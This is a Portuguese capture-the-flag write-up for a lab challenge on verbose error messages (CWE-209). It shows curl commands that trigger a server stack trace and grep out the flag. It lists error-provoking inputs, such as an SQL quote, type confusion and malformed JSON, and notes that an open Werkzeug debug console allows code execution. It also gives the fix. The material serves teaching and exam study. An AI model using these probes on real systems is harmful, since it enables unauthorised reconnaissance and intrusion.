# leak10 — Erro verboso (stack trace) com a flag lá dentro

| | |
|---|---|
| Tipo | infoleak |
| Alvo | `http://leak10.chal.deti:8019` |
| CWEs dados | CWE-209 (Generation of Error Message Containing Sensitive Information) |
| Dicas dadas | "Make it stumble once it will spill its insides look at what it bled" (dificuldade: introductory) |
| Flag | submetida na plataforma |

## TL;DR (para o exame)

Forçar um erro no servidor (`/crash`) → a resposta 500 traz o stack trace completo, e a flag
está no texto do erro.

## Como reconhecer

- "Make it stumble once" = provocar um erro (basta um).
- "it will spill its insides" = o erro mostra o interior da app (traceback, variáveis, caminhos).
- "look at what it bled" = ler o que veio na mensagem de erro.
- CWE-209 = mensagem de erro com informação sensível. O CWE por si só já diz "faz crashar".

## Passo a passo

1. `/` → página simples.
2. Provocar um erro. Aqui bastou a rota `/crash`:
   ```bash
   curl -s -i http://leak10.chal.deti:8019/crash
   ```
   → `500 Internal Server Error` com o traceback da app.
3. Ler o traceback: a flag aparece no texto do erro.

## Payload / exploit final

```bash
export T=http://leak10.chal.deti:8019
curl -s $T/crash | grep -o 'flag{[^}]*}'
```
Se não houver uma rota óbvia, outras formas de fazer a app tropeçar:
```bash
curl -s "$T/error"; curl -s "$T/500"
curl -s "$T/item?id='"           # aspa → erro SQL
curl -s "$T/item?id=abc"         # texto onde se espera um inteiro
curl -s "$T/item?id[]=1"         # array onde se espera texto
curl -s "$T/%"                   # encoding inválido
curl -s -X POST $T/api -H 'Content-Type: application/json' -d '{bad json'
```

## Porque funciona

A app corre em modo debug (ou com um handler de erros que devolve a exceção ao cliente). Quando
rebenta, o servidor envia o traceback inteiro, com o código, os valores das variáveis e os
segredos que estejam na mensagem, em vez de uma página de erro genérica.

## Correção

Desligar o modo debug em produção. Ter um handler de erros que devolve só uma mensagem genérica
("Erro interno", com um id de referência) e guarda o traceback nos logs do servidor. Nunca pôr
segredos em mensagens de exceção.

## Becos sem saída / notas

- Ler o traceback todo, não só a última linha: o segredo pode estar no código mostrado, nos
  valores das variáveis ou nos caminhos (`/app/app.py` → pistas para backups e LFI).
- Num traceback do Werkzeug pode haver uma consola interativa (se não tiver PIN) → execução de código.
- Um erro SQL na resposta também é sinal de SQLi → [06-sqli](../../../../06-sqli/README.md).

## Notas relacionadas

- [verbose-errors](../../../../02-info-leak/verbose-errors.md)
- [debug-endpoints](../../../../02-info-leak/debug-endpoints.md)
